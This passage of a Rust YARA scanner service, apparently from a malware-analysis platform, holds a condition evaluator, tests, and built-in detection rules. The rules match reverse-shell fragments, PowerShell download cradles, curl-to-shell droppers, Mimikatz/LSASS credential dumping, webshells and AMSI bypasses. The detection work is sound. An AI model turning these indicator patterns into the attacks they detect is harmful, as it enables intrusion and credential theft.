            // The real count can be any number from the kept one up.
            CondTok::Eq if self.assume && open_lhs.or(open_rhs).is_some() => {
                match (open_lhs, open_rhs) {
                    (Some(kept), None) => b >= kept,
                    (None, Some(kept)) => a >= kept,
                    _ => true,
                }
            }
            CondTok::Eq => a == b,
            CondTok::Ne => a != b,
            CondTok::Lt => a < b,
            CondTok::Le => a <= b,
            CondTok::Gt => a > b,
            CondTok::Ge => a >= b,
            _ => unreachable!(),
        };
        Ok(EvalVal::Bool(res))
    }

    fn eval_of_set(&mut self, quantifier: &CondTok) -> Result<EvalVal, String> {
        // Expect `of`
        if !matches!(self.next(), Some(CondTok::Of)) {
            return Err("expected 'of' after quantifier".to_string());
        }
        let target_ids: Vec<&'a str> = match self.next() {
            Some(CondTok::Them) => {
                let mut seen: HashSet<&'a str> = HashSet::new();
                self.string_order
                    .iter()
                    .map(String::as_str)
                    .filter(|s| seen.insert(*s))
                    .collect()
            }
            Some(CondTok::LParen) => {
                let mut ids = Vec::new();
                let mut seen_ids: HashSet<&'a str> = HashSet::new();
                let mut seen_wilds: HashSet<&'a str> = HashSet::new();
                loop {
                    match self.next() {
                        Some(CondTok::StringRef(s)) => {
                            if seen_ids.insert(s.as_str()) {
                                ids.push(s.as_str());
                            }
                        }
                        Some(CondTok::StringWild(prefix)) => {
                            if seen_wilds.insert(prefix.as_str()) {
                                for candidate in self.string_order {
                                    if candidate.starts_with(prefix.as_str())
                                        && seen_ids.insert(candidate.as_str())
                                    {
                                        ids.push(candidate.as_str());
                                    }
                                }
                            }
                        }
                        Some(CondTok::RParen) => break,
                        Some(CondTok::Comma) => continue,
                        other => return Err(format!("unexpected token in string set: {other:?}")),
                    }
                    if matches!(self.peek(), Some(CondTok::Comma)) {
                        self.next();
                    } else if matches!(self.peek(), Some(CondTok::RParen)) {
                        self.next();
                        break;
                    }
                }
                ids
            }
            other => {
                return Err(format!(
                    "expected 'them' or '(...)' after 'of', got {other:?}"
                ))
            }
        };

        let matched_count = target_ids
            .iter()
            .filter(|&&id| self.matches.get(id).map(|v| !v.is_empty()).unwrap_or(false))
            .count();

        let ok = match quantifier {
            CondTok::Any => matched_count >= 1,
            CondTok::All => !target_ids.is_empty() && matched_count == target_ids.len(),
            CondTok::NoneKw => matched_count == 0,
            CondTok::Int(n) => matched_count >= (*n).max(0) as usize,
            _ => false,
        };
        Ok(EvalVal::Bool(ok))
    }

    fn parse_primary(&mut self) -> Result<EvalVal, String> {
        let tok = self
            .next()
            .ok_or_else(|| "unexpected end of condition".to_string())?;
        match tok {
            CondTok::LParen => {
                let inner = self.parse_or()?;
                if !matches!(self.next(), Some(CondTok::RParen)) {
                    return Err("expected ')'".to_string());
                }
                Ok(inner)
            }
            CondTok::True => Ok(EvalVal::Bool(true)),
            CondTok::False => Ok(EvalVal::Bool(false)),
            CondTok::Filesize => Ok(EvalVal::Int(self.original_file_len as i64)),
            CondTok::StringRef(id) => {
                if let Some(hit) = self.parse_string_position(id)? {
                    return Ok(EvalVal::Bool(hit));
                }
                let hit = self
                    .matches
                    .get(id.as_str())
                    .map(|v| !v.is_empty())
                    .unwrap_or(false);
                Ok(EvalVal::Bool(hit))
            }
            CondTok::StringCount(id) => {
                let cnt = self.matches.get(id.as_str()).map(|v| v.len()).unwrap_or(0);
                if self.cut_short.contains(id.as_str()) {
                    self.unsure = true;
                    if self.assume {
                        return Ok(EvalVal::Int(i64::MAX));
                    }
                }
                Ok(EvalVal::Int(cnt as i64))
            }
            CondTok::StringOffset(id) => {
                let off = self
                    .matches
                    .get(id.as_str())
                    .and_then(|v| v.first())
                    .map(|m| m.offset() as i64)
                    .unwrap_or(-1);
                Ok(EvalVal::Int(off))
            }
            q @ (CondTok::Any | CondTok::All | CondTok::NoneKw) => self.eval_of_set(q),
            CondTok::Int(n) => {
                if matches!(self.peek(), Some(CondTok::Of)) {
                    self.eval_of_set(&CondTok::Int(*n))
                } else {
                    Ok(EvalVal::Int(*n))
                }
            }
            CondTok::Ident(func) => {
                // Support uint8(off), uint16(off), uint32(off), uint16be(off), uint32be(off)
                if !matches!(self.next(), Some(CondTok::LParen)) {
                    return Err(format!("unexpected identifier '{func}' in condition"));
                }
                let off = self.parse_or()?.as_int().max(0) as usize;
                if !matches!(self.next(), Some(CondTok::RParen)) {
                    return Err(format!("expected ')' after {func}(...)"));
                }
                let val: i64 = match func.as_str() {
                    "uint8" => self.data.get(off).map(|&b| i64::from(b)).unwrap_or(-1),
                    "uint16" => self
                        .data
                        .get(off..off + 2)
                        .map(|s| i64::from(u16::from_le_bytes([s[0], s[1]])))
                        .unwrap_or(-1),
                    "uint16be" => self
                        .data
                        .get(off..off + 2)
                        .map(|s| i64::from(u16::from_be_bytes([s[0], s[1]])))
                        .unwrap_or(-1),
                    "uint32" => self
                        .data
                        .get(off..off + 4)
                        .map(|s| i64::from(u32::from_le_bytes([s[0], s[1], s[2], s[3]])))
                        .unwrap_or(-1),
                    "uint32be" => self
                        .data
                        .get(off..off + 4)
                        .map(|s| i64::from(u32::from_be_bytes([s[0], s[1], s[2], s[3]])))
                        .unwrap_or(-1),
                    _ => return Err(format!("unsupported condition function '{func}'")),
                };
                Ok(EvalVal::Int(val))
            }
            other => Err(format!("unexpected token {other:?} in condition")),
        }
    }
}

/// Check that this engine can evaluate the rule's condition, so an unsupported rule is refused when
/// it is added rather than failing quietly on every scan.
pub fn check_rule(rule: &YaraRule) -> Result<(), String> {
    for def in &rule.strings {
        if let StringPatternKind::Regex {
            pattern, nocase, ..
        } = &def.kind
        {
            compile_yara_regex(pattern, *nocase).map_err(|e| {
                format!(
                    "rule '{}': pattern {} cannot be used: {e}",
                    rule.name, def.id
                )
            })?;
        }
    }
    let toks = tokenize_condition(&rule.condition)?;
    let order: Vec<String> = rule.strings.iter().map(|d| d.id.clone()).collect();
    let no_matches = BTreeMap::new();
    let mut eval = CondEval {
        toks: &toks,
        pos: 0,
        depth: 0,
        data: &[],
        original_file_len: 0,
        string_order: &order,
        matches: &no_matches,
        cut_short: &HashSet::new(),
        assume: false,
        unsure: false,
    };
    eval.parse_condition()
        .map(|_| ())
        .map_err(|e| format!("rule '{}': {e}", rule.name))
}

/// Evaluate a single parsed `YaraRule` against `data`, returning `Some(RuleMatch)` if matched.
pub fn evaluate_rule(rule: &YaraRule, data: &[u8]) -> Result<Option<RuleMatch>, String> {
    let scan_data = if data.len() > MAX_YARA_SCAN_BYTES {
        &data[..MAX_YARA_SCAN_BYTES]
    } else {
        data
    };
    let toks = tokenize_condition(&rule.condition)?;
    let limit = match_limit(&toks);
    let mut match_map: BTreeMap<&str, Vec<MatchEntry>> = BTreeMap::new();
    let mut order = Vec::with_capacity(rule.strings.len());
    for def in &rule.strings {
        order.push(def.id.clone());
        let hits: Vec<MatchEntry> = find_string_matches(def, scan_data, limit)
            .into_iter()
            .map(MatchEntry::Full)
            .collect();
        if hits.is_empty() {
            match_map.remove(def.id.as_str());
        } else {
            match_map.insert(def.id.as_str(), hits);
        }
    }

    let mut eval = CondEval {
        toks: &toks,
        pos: 0,
        depth: 0,
        data: scan_data,
        original_file_len: data.len(),
        string_order: &order,
        matches: &match_map,
        cut_short: &HashSet::new(),
        assume: false,
        unsure: false,
    };
    let result = eval.parse_condition()?.as_bool();
    if result {
        let mut flat = Vec::new();
        for (id, hits) in match_map {
            for entry in hits {
                flat.push(entry.into_string_match(id, scan_data));
            }
        }
        flat.sort_by_key(|m| m.offset);
        Ok(Some(RuleMatch {
            rule: rule.clone(),
            matches: flat,
        }))
    } else {
        Ok(None)
    }
}

fn meta_str<'a>(meta: &'a BTreeMap<String, MetaValue>, keys: &[&str]) -> Option<&'a str> {
    for &k in keys {
        if let Some(MetaValue::Str(s)) = meta.get(k) {
            if !s.trim().is_empty() {
                return Some(s.trim());
            }
        }
    }
    None
}

fn meta_score(meta: &BTreeMap<String, MetaValue>) -> i32 {
    match meta.get("score") {
        Some(MetaValue::Int(n)) => {
            (*n).clamp(i64::from(MIN_YARA_SCORE), i64::from(MAX_YARA_SCORE)) as i32
        }
        Some(MetaValue::Str(s)) => s
            .trim()
            .parse::<i64>()
            .map(|n| n.clamp(i64::from(MIN_YARA_SCORE), i64::from(MAX_YARA_SCORE)) as i32)
            .unwrap_or(500),
        _ => 500,
    }
}

fn meta_attack_ids(meta: &BTreeMap<String, MetaValue>) -> Vec<String> {
    let Some(raw) = meta_str(meta, &["mitre_attack", "attack_id", "mitre_attck"]) else {
        return Vec::new();
    };
    raw.split(|c: char| c == ',' || c.is_whitespace() || c == ';')
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(|s| s.to_ascii_uppercase())
        .collect()
}

#[async_trait]
impl GantryService for YaraScannerService {
    fn spec(&self) -> ServiceSpec {
        service_spec(
            SERVICE_NAME,
            SERVICE_VERSION,
            "Pure-Rust YARA rule engine scanning files against all deployed detection signatures.",
            "Antivirus",
            ServiceStage::Core,
            ".*",
            Some("empty|metadata/.*"),
            30,
            false,
            Vec::new(),
            vec![
                heuristic_def(
                    SERVICE_NAME,
                    "YARA-1",
                    "YARA Signature Match",
                    "File matched one or more deployed YARA detection signatures.",
                    "*",
                    500,
                    Some(2000),
                    &[],
                ),
                heuristic_def(
                    SERVICE_NAME,
                    "YARA-2",
                    "YARA Scan Truncated / Safety Limit Reached",
                    "YARA scan hit a size or complexity budget limit; results may be incomplete.",
                    "*",
                    0,
                    Some(0),
                    &[],
                ),
            ],
        )
    }

    fn scan_engine(
        &self,
        _classification: &str,
        _settings: &BTreeMap<String, serde_json::Value>,
    ) -> Option<ScanEngineAvailability> {
        Some(ScanEngineAvailability::Ready)
    }

    async fn execute(&self, req: &ServiceRequest) -> anyhow::Result<ServiceOutput> {
        if req.file_bytes.is_empty() {
            return Ok(ServiceOutput::default());
        }

        let signatures = req.signatures.deployed_signatures();
        let ruleset = self.get_or_compile_ruleset_async(signatures).await?;

        let bytes = Arc::clone(&req.file_bytes);
        let submission_cls = req.file_info.classification.clone();
        let markings = self.markings.clone();

        let scan_outcome = tokio::task::spawn_blocking(move || {
            ruleset.scan_with_meta_filtered(&bytes, |sig_meta| {
                is_signature_accessible_for_submission(
                    &submission_cls,
                    &sig_meta.classification,
                    markings.as_deref(),
                )
            })
        })
        .await
        .map_err(|e| anyhow::anyhow!("YARA scan task failed: {e}"))?;

        let mut out = ResultBuilder::new();

        for (hit, sig_meta) in scan_outcome.hits {
            let score = meta_score(&hit.rule.meta);
            let attack_ids = meta_attack_ids(&hit.rule.meta);
            let attack_refs: Vec<&str> = attack_ids.iter().map(String::as_str).collect();
            let description = meta_str(&hit.rule.meta, &["description"])
                .map(str::to_string)
                .or_else(|| sig_meta.description.clone())
                .unwrap_or_else(|| format!("Matched YARA rule {}", hit.rule.name));

            let sig_tag = format!("{}.{}", sig_meta.source, hit.rule.name);
            let mut sigs = BTreeMap::new();
            sigs.insert(sig_tag.clone(), hit.matches.len().max(1) as u32);

            let rows: Vec<YaraMatchRow> = hit
                .matches
                .iter()
                .take(50)
                .map(|m| YaraMatchRow {
                    identifier: m.id.clone(),
                    offset: format!("0x{:X}", m.offset),
                    length: m.length,
                    snippet: m.snippet.clone(),
                })
                .collect();

            let mut sec = SectionBuilder::new(format!("YARA Match: {}", hit.rule.name))
                .table(&rows)
                .classification(sig_meta.classification)
                .heuristic(section_heuristic(
                    "YARA-1",
                    "YARA Signature Match",
                    score,
                    &attack_refs,
                    sigs,
                    description,
                ))
                .tag("file.rule.yara", sig_tag);

            let implant = meta_str(&hit.rule.meta, &["implant", "malware_family", "family"])
                .unwrap_or(&hit.rule.name);
            sec = sec.tag("attribution.implant", implant.to_string());

            out.add_section(sec);
        }

        if scan_outcome.truncated {
            let mut sigs = BTreeMap::new();
            sigs.insert(
                "yara_scan_truncated".to_string(),
                scan_outcome.truncation_reasons.len().max(1) as u32,
            );
            // Whatever was left out may be where the malware is, so this is not a finished scan.
            out.add_temp_data(
                crate::SCAN_INCOMPLETE_KEY,
                serde_json::json!(scan_outcome
                    .truncation_reasons
                    .first()
                    .map_or("a safety limit was reached", String::as_str)),
            );
            let body = if scan_outcome.truncation_reasons.is_empty() {
                "YARA scan hit a safety budget limit; results may be incomplete.".to_string()
            } else {
                scan_outcome.truncation_reasons.join("\n")
            };
            let warn_sec = SectionBuilder::new("YARA Scan Truncated (Safety Limit Reached)")
                .text(body)
                .heuristic(section_heuristic(
                    "YARA-2",
                    "YARA Scan Truncated / Safety Limit Reached",
                    0,
                    &[],
                    sigs,
                    "YARA scan reached a safety cap and did not evaluate all bytes/steps.",
                ))
                .tag("file.behavior", "yara_scan_truncated");
            out.add_section(warn_sec);
        }

        Ok(out.build())
    }
}

/// Original `Suspicious_PDF_JavaScript` body. It matched the bare 3-byte tokens `/JS` and
/// `/AA`, which occur by chance inside compressed image/font streams of large PDFs, so
/// benign documents scored 500. Kept so stored copies can be upgraded in place.
const PDF_JS_RULE_V1: &str = r#"
rule Suspicious_PDF_JavaScript : pdf javascript {
    meta:
        description = "PDF document with embedded JavaScript and automatic action trigger"
        author = "Gantry"
        score = 500
        mitre_attack = "T1204.002, T1059.007"
        implant = "PDF-ActiveContent"
    strings:
        $pdf = "%PDF-" ascii
        $js1 = "/JavaScript" ascii
        $js2 = "/JS" ascii
        $act1 = "/OpenAction" ascii
        $act2 = "/AA" ascii
        $act3 = "/Launch" ascii
    condition:
        $pdf and any of ($js*) and any of ($act*)
}
"#;

/// Second shipped body: required value syntax after each key, but only whitespace as a
/// separator, so PDF comments between tokens (valid syntax) evaded it.
const PDF_JS_RULE_V2: &str = r#"
rule Suspicious_PDF_JavaScript : pdf javascript {
    meta:
        description = "PDF document with embedded JavaScript and automatic action trigger"
        author = "Gantry"
        score = 500
        mitre_attack = "T1204.002, T1059.007"
        implant = "PDF-ActiveContent"
    strings:
        $pdf = "%PDF-" ascii
        $js1 = /\/S\s*\/JavaScript[\s\/>]/ ascii
        $js2 = /\/JS\s*(\(|<[0-9A-Fa-f\s]|[0-9]+\s+[0-9]+\s+R)/ ascii
        $act1 = /\/OpenAction\s*(\[|<<|[0-9]+\s+[0-9]+\s+R)/ ascii
        $act2 = /\/AA\s*(<<|[0-9]+\s+[0-9]+\s+R)/ ascii
        $act3 = /\/S\s*\/Launch[\s\/>]/ ascii
    condition:
        $pdf and any of ($js*) and any of ($act*)
}
"#;

/// Current body. Requires each key to be followed by the value syntax it takes in a real PDF object
/// (string, hex string, dictionary, array or indirect reference), not just the name bytes,
/// allowing PDF whitespace or `%` comments between tokens.
const PDF_JS_RULE_V3: &str = r#"
rule Suspicious_PDF_JavaScript : pdf javascript {
    meta:
        description = "PDF document with embedded JavaScript and automatic action trigger"
        author = "Gantry"
        score = 500
        mitre_attack = "T1204.002, T1059.007"
        implant = "PDF-ActiveContent"
    strings:
        $pdf = "%PDF-" ascii
        $js1 = /\/S(\s|%[^\r\n]*[\r\n])*\/JavaScript[\s\/>%]/ ascii
        $js2 = /\/JS(\s|%[^\r\n]*[\r\n])*(\(|<[0-9A-Fa-f\s]|[0-9]+(\s|%[^\r\n]*[\r\n])+[0-9]+(\s|%[^\r\n]*[\r\n])+R)/ ascii
        $act1 = /\/OpenAction(\s|%[^\r\n]*[\r\n])*(\[|<<|[0-9]+(\s|%[^\r\n]*[\r\n])+[0-9]+(\s|%[^\r\n]*[\r\n])+R)/ ascii
        $act2 = /\/AA(\s|%[^\r\n]*[\r\n])*(<<|[0-9]+(\s|%[^\r\n]*[\r\n])+[0-9]+(\s|%[^\r\n]*[\r\n])+R)/ ascii
        $act3 = /\/S(\s|%[^\r\n]*[\r\n])*\/Launch[\s\/>%]/ ascii
    condition:
        $pdf and any of ($js*) and any of ($act*)
}
"#;

/// `(signature id, superseded rule body)` pairs. A stored built-in whose body still equals a
/// superseded version is replaced with the current body on startup; edited copies are kept.
pub fn superseded_builtin_signature_bodies() -> &'static [(&'static str, &'static str)] {
    &[
        ("gantry_pdf_js", PDF_JS_RULE_V1),
        ("gantry_pdf_js", PDF_JS_RULE_V2),
    ]
}

fn builtin_signature_timestamp() -> DateTime<Utc> {
    static BUILTIN_TS: OnceLock<DateTime<Utc>> = OnceLock::new();
    *BUILTIN_TS.get_or_init(Utc::now)
}

fn make_builtin_sig(id: &str, name: &str, description: &str, data: &str) -> Signature {
    Signature {
        id: id.to_string(),
        signature_id: id.to_string(),
        name: name.to_string(),
        source: "gantry_builtin".to_string(),
        sig_type: "yara".to_string(),
        data: data.trim().to_string(),
        status: SignatureStatus::Deployed,
        classification: DEFAULT_CLASSIFICATION.to_string(),
        author: Some("Gantry Built-in Rules".to_string()),
        description: Some(description.to_string()),
        last_modified: builtin_signature_timestamp(),
        order: 1,
        stats: Stats::default(),
    }
}

/// 12 built-in high-signal YARA signatures shipped with Gantry.
pub fn default_signatures() -> Vec<Signature> {
    vec![
        make_builtin_sig(
            "gantry_eicar_test",
            "EICAR_Test_File",
            "Detects the standard 68-byte EICAR Anti-Virus Test File.",
            r#"
rule EICAR_Test_File : test eicar {
    meta:
        description = "Standard EICAR antivirus test string"
        author = "Gantry"
        score = 1000
        mitre_attack = "T1204"
        implant = "EICAR-Test-File"
    strings:
        $eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*" ascii
    condition:
        $eicar and filesize < 1KB
}
"#,
        ),
        make_builtin_sig(
            "gantry_ps_download_cradle",
            "PowerShell_Download_Cradle",
            "Detects PowerShell in-memory download and execution cradles.",
            r#"
rule PowerShell_Download_Cradle : powershell downloader {
    meta:
        description = "PowerShell download cradle combining remote fetch with IEX/Invoke-Expression"
        author = "Gantry"
        score = 600
        mitre_attack = "T1059.001, T1105"
        implant = "PowerShell-Cradle"
    strings:
        $exec1 = "Invoke-Expression" nocase ascii wide
        $exec2 = "IEX" nocase ascii wide
        $dl1 = "DownloadString" nocase ascii wide
        $dl2 = "DownloadData" nocase ascii wide
        $dl3 = "Invoke-WebRequest" nocase ascii wide
        $dl4 = "Net.WebClient" nocase ascii wide
        $enc = "-EncodedCommand" nocase ascii wide
    condition:
        (any of ($exec*) and any of ($dl*)) or ($enc and any of ($dl*))
}
"#,
        ),
        make_builtin_sig(
            "gantry_reverse_shell",
            "Reverse_Shell_Patterns",
            "Detects common Bash, Netcat, Python, and PowerShell reverse shell commands.",
            r#"
rule Reverse_Shell_Patterns : shell c2 {
    meta:
        description = "Common interactive reverse shell one-liners and socket redirects"
        author = "Gantry"
        score = 750
        mitre_attack = "T1059.004, T1071"
        implant = "ReverseShell"
    strings:
        $bash_tcp = "/dev/tcp/" ascii
        $bash_i = "bash -i" ascii
        $nc_e = /nc(at)?\s+-[a-zA-Z]*e\s+\/bin\/(ba)?sh/ ascii
        $py_sock = "socket.connect" ascii
        $py_dup = "os.dup2" ascii
        $ps_tcp = "System.Net.Sockets.TCPClient" nocase ascii wide
    condition:
        ($bash_tcp and $bash_i) or $nc_e or ($py_sock and $py_dup) or $ps_tcp
}
"#,
        ),
        make_builtin_sig(
            "gantry_pe_injection",
            "Suspicious_PE_Injection_Strings",
            "Detects Windows PE binaries referencing classic process injection APIs.",
            r#"
rule Suspicious_PE_Injection_Strings : pe injection {
    meta:
        description = "Windows executable containing process injection API cluster"
        author = "Gantry"
        score = 700
        mitre_attack = "T1055"
        implant = "PE-ProcessInjector"
    strings:
        $mz = { 4D 5A }
        $a1 = "VirtualAllocEx" ascii
        $a2 = "WriteProcessMemory" ascii
        $a3 = "CreateRemoteThread" ascii
        $a4 = "NtUnmapViewOfSection" ascii
        $a5 = "QueueUserAPC" ascii
    condition:
        $mz and 2 of ($a*)
}
"#,
        ),
        make_builtin_sig(
            "gantry_office_macro_autoopen",
            "Office_Macro_AutoOpen",
            "Detects Office documents with AutoOpen/Document_Open macro execution triggers.",
            r#"
rule Office_Macro_AutoOpen : office macro {
    meta:
        description = "Office VBA macro with auto-execution trigger and shell invocation"
        author = "Gantry"
        score = 650
        mitre_attack = "T1566.001, T1059.005"
        implant = "Office-Macro-Dropper"
    strings:
        $auto1 = "AutoOpen" nocase ascii wide
        $auto2 = "Document_Open" nocase ascii wide
        $auto3 = "Workbook_Open" nocase ascii wide
        $auto4 = "Auto_Open" nocase ascii wide
        $exec1 = "WScript.Shell" nocase ascii wide
        $exec2 = "CreateObject" nocase ascii wide
        $exec3 = "Shell(" nocase ascii wide
        $exec4 = "powershell" nocase ascii wide
    condition:
        any of ($auto*) and any of ($exec*)
}
"#,
        ),
        make_builtin_sig(
            "gantry_webshell",
            "Webshell_PHP_ASP_JSP",
            "Detects PHP, ASP, and JSP web shells executing request parameters.",
            r#"
rule Webshell_PHP_ASP_JSP : webshell {
    meta:
        description = "Server-side PHP/ASP/JSP webshell command execution pattern"
        author = "Gantry"
        score = 800
        mitre_attack = "T1059, T1190"
        implant = "WebShell"
    strings:
        $php_tag = "<?php" nocase ascii
        $php_exec = /(eval|assert|system|shell_exec|passthru)\s*\(\s*\$_(POST|GET|REQUEST|COOKIE)/ nocase ascii
        $jsp_exec = "Runtime.getRuntime().exec(" ascii
        $asp_exec = /eval\s*\(\s*Request\.(Item|Form|QueryString)/ nocase ascii
    condition:
        ($php_tag and $php_exec) or $jsp_exec or $asp_exec
}
"#,
        ),
        make_builtin_sig(
            "gantry_cred_dumper",
            "Credential_Dumper_Mimikatz_LSASS",
            "Detects Mimikatz and LSASS memory credential dumping indicators.",
            r#"
rule Credential_Dumper_Mimikatz_LSASS : credential_access {
    meta:
        description = "Mimikatz or LSASS memory credential dumper indicators"
        author = "Gantry"
        score = 900
        mitre_attack = "T1003.001"
        implant = "Mimikatz"
    strings:
        $m1 = "sekurlsa::logonpasswords" nocase ascii wide
        $m2 = "lsadump::sam" nocase ascii wide
        $m3 = "gentilkiwi" nocase ascii wide
        $m4 = "mimikatz" nocase ascii wide
        $dump = "MiniDumpWriteDump" ascii wide
        $lsass = "lsass.exe" nocase ascii wide
    condition:
        any of ($m*) or ($dump and $lsass)
}
"#,
        ),
        make_builtin_sig(
            "gantry_ransomware_note",
            "Ransomware_Note_Indicators",
            "Detects ransomware ransom demand notes referencing file encryption and crypto payment.",
            r#"
rule Ransomware_Note_Indicators : ransomware {
    meta:
        description = "Ransomware demand note indicating encrypted files and ransom payment instructions"
        author = "Gantry"
        score = 850
        mitre_attack = "T1486"
        implant = "Ransomware-Note"
    strings:
        $enc1 = "your files have been encrypted" nocase ascii wide
        $enc2 = "all your files are encrypted" nocase ascii wide
        $enc3 = "decrypt your files" nocase ascii wide
        $pay1 = "bitcoin" nocase ascii wide
        $pay2 = "tor browser" nocase ascii wide
        $pay3 = ".onion" nocase ascii wide
        $pay4 = "ransom" nocase ascii wide
    condition:
        any of ($enc*) and any of ($pay*)
}
"#,
        ),
        make_builtin_sig(
            "gantry_pdf_js",
            "Suspicious_PDF_JavaScript",
            "Detects PDF files combining embedded JavaScript with automatic execution triggers.",
            PDF_JS_RULE_V3,
        ),
        make_builtin_sig(
            "gantry_encoded_bash_dropper",
            "Encoded_Bash_Dropper",
            "Detects encoded Bash droppers decoding Base64 or curling remote scripts into a shell.",
            r#"
rule Encoded_Bash_Dropper : linux dropper {
    meta:
        description = "Shell dropper piping remote download or base64-decoded payload into sh/bash"
        author = "Gantry"
        score = 600
        mitre_attack = "T1059.004, T1027"
        implant = "Bash-Dropper"
    strings:
        $b64_pipe = /base64\s+(-d|--decode)\s*\|\s*(ba)?sh/ ascii
        $curl_pipe = /(curl|wget)\s+[^\n|]{4,120}\|\s*(ba)?sh/ ascii
    condition:
        any of them
}
"#,
        ),
        make_builtin_sig(
            "gantry_html_smuggling",
            "HTML_Smuggling_Dropper",
            "Detects HTML smuggling scripts assembling binary blobs client-side.",
            r#"
rule HTML_Smuggling_Dropper : html smuggling {
    meta:
        description = "HTML smuggling combining atob() decoding with Blob/URL.createObjectURL delivery"
        author = "Gantry"
        score = 550
        mitre_attack = "T1027.006"
        implant = "HTML-Smuggler"
    strings:
        $atob = "atob(" ascii
        $blob = "new Blob(" ascii
        $u8 = "Uint8Array" ascii
        $url = "createObjectURL" ascii
    condition:
        $atob and ($blob or $u8) and $url
}
"#,
        ),
        make_builtin_sig(
            "gantry_amsi_etw_bypass",
            "Windows_AMSI_ETW_Bypass",
            "Detects PowerShell or binary AMSI/ETW defense evasion bypasses.",
            r#"
rule Windows_AMSI_ETW_Bypass : evasion amsi {
    meta:
        description = "AMSI or ETW patching/bypass indicator"
        author = "Gantry"
        score = 750
        mitre_attack = "T1562.001"
        implant = "AMSI-Bypass"
    strings:
        $a1 = "AmsiScanBuffer" ascii wide
        $a2 = "amsiInitFailed" nocase ascii wide
        $a3 = "System.Management.Automation.AmsiUtils" nocase ascii wide
        $e1 = "EtwEventWrite" ascii wide
    condition:
        any of ($a*) or $e1
}
"#,
        ),
    ]
}

#[cfg(test)]
mod tests {
    use std::sync::{Arc, RwLock};

    use chrono::Duration;
    use gantry_identify::identify_bytes_with_name;
    use gantry_models::FileInfo;

    use super::*;
    use crate::sdk::{
        DefaultSignatureProvider, NoopListLookup, SignatureProvider, StaticSignatureProvider,
    };

    struct MutableSignatureProvider {
        signatures: RwLock<Vec<Signature>>,
    }

    impl MutableSignatureProvider {
        fn new(signatures: Vec<Signature>) -> Self {
            Self {
                signatures: RwLock::new(signatures),
            }
        }

        fn set(&self, signatures: Vec<Signature>) {
            *self.signatures.write().unwrap() = signatures;
        }
    }

    impl SignatureProvider for MutableSignatureProvider {
        fn deployed_signatures(&self) -> Vec<Signature> {
            self.signatures.read().unwrap().clone()
        }
    }

    fn make_test_request(
        file_name: &str,
        bytes: Vec<u8>,
        signatures: Arc<dyn SignatureProvider>,
    ) -> ServiceRequest {
        let ident = identify_bytes_with_name(&bytes, Some(file_name));
        let now = Utc::now();
        let file_info = FileInfo {
            sha256: ident.sha256.clone(),
            sha1: ident.sha1,
            md5: ident.md5,
            ssdeep: ident.ssdeep,
            tlsh: None,
            size: ident.size,
            file_type: ident.file_type,
            mime: Some(ident.mime),
            magic: ident.magic,
            entropy: ident.entropy,
            ascii: ident.ascii,
            hex: ident.hex,
            seen_first: now,
            seen_last: now,
            seen_count: 1,
            classification: DEFAULT_CLASSIFICATION.to_string(),
            expiry_ts: None,
            is_section_image: false,
            is_supplementary: false,
            labels: Vec::new(),
            uri_info: None,
        };
        ServiceRequest {
            sid: "test-sid".to_string(),
            sha256: ident.sha256,
            file_name: file_name.to_string(),
            file_bytes: Arc::new(bytes),
            file_info,
            depth: 0,
            max_depth: 5,
            deep_scan: false,
            service_params: BTreeMap::new(),
            temp_data: BTreeMap::new(),
            lists: Arc::new(NoopListLookup),
            signatures,
        }
    }

    fn make_custom_sig(id: &str, name: &str, data: &str) -> Signature {
        Signature {
            id: id.to_string(),
            signature_id: id.to_string(),
            name: name.to_string(),
            source: "unit_test".to_string(),
            sig_type: "yara".to_string(),
            data: data.trim().to_string(),
            status: SignatureStatus::Deployed,
            classification: DEFAULT_CLASSIFICATION.to_string(),
            author: None,
            description: None,
            last_modified: Utc::now(),
            order: 1,
            stats: Stats::default(),
        }
    }

    fn assert_compiled_matches_naive(rules: &[YaraRule], data: &[u8]) {
        let compiled = CompiledYaraRuleset::compile(rules.to_vec());
        let compiled_hits = compiled.scan(data);

        let mut naive_hits = Vec::new();
        for rule in rules {
            if let Ok(Some(hit)) = evaluate_rule(rule, data) {
                naive_hits.push(hit);
            }
        }

        assert_eq!(
            compiled_hits.len(),
            naive_hits.len(),
            "matched rule count diverged: compiled={:?}, naive={:?}",
            compiled_hits
                .iter()
                .map(|h| &h.rule.name)
                .collect::<Vec<_>>(),
            naive_hits.iter().map(|h| &h.rule.name).collect::<Vec<_>>(),
        );

        for (c, n) in compiled_hits.iter().zip(naive_hits.iter()) {
            assert_eq!(c.rule.name, n.rule.name);
            assert_eq!(
                c.matches, n.matches,
                "string matches diverged for rule '{}'",
                c.rule.name
            );
        }
    }

    #[tokio::test]
    async fn ruleset_cache_compiles_once_for_unchanged_signatures_and_invalidates_on_change() {
        let svc = YaraScannerService::new();
        assert_eq!(svc.compile_count(), 0);

        let sig1 = make_custom_sig(
            "sig_1",
            "Alpha_Rule",
            r#"
rule Alpha_Rule {
    strings:
        $a = "ALPHA_MARKER" nocase ascii wide
    condition:
        $a
}
"#,
        );
        let provider = Arc::new(MutableSignatureProvider::new(vec![sig1.clone()]));

        // Scan file #1 -> compiles ruleset once
        let req1 = make_test_request(
            "file1.txt",
            b"contains alpha_marker here".to_vec(),
            provider.clone(),
        );
        let out1 = svc.execute(&req1).await.unwrap();
        assert_eq!(out1.sections.len(), 1);
        assert_eq!(svc.compile_count(), 1);

        // Scan file #2 (different content, unchanged signatures) -> cache hit, STILL compile_count == 1
        let req2 = make_test_request(
            "file2.txt",
            b"completely benign payload".to_vec(),
            provider.clone(),
        );
        let out2 = svc.execute(&req2).await.unwrap();
        assert!(out2.sections.is_empty());
        assert_eq!(svc.compile_count(), 1);

        // Add a second deployed signature -> cache invalidated -> compile_count == 2
        let sig2 = make_custom_sig(
            "sig_2",
            "Beta_Rule",
            r#"
rule Beta_Rule {
    strings:
        $b = "BETA_MARKER" ascii
    condition:
        $b
}
"#,
        );
        provider.set(vec![sig1.clone(), sig2.clone()]);

        let req3 = make_test_request(
            "file3.txt",
            b"trigger BETA_MARKER now".to_vec(),
            provider.clone(),
        );
        let out3 = svc.execute(&req3).await.unwrap();
        assert_eq!(out3.sections.len(), 1);
        assert!(out3.sections[0].title_text.contains("Beta_Rule"));
        assert_eq!(svc.compile_count(), 2);

        // Modify an existing signature's rule data -> cache invalidated -> compile_count == 3
        let mut sig2_modified = sig2.clone();
        sig2_modified.data = r#"
rule Beta_Rule {
    strings:
        $b = "GAMMA_MARKER" ascii
    condition:
        $b
}
"#
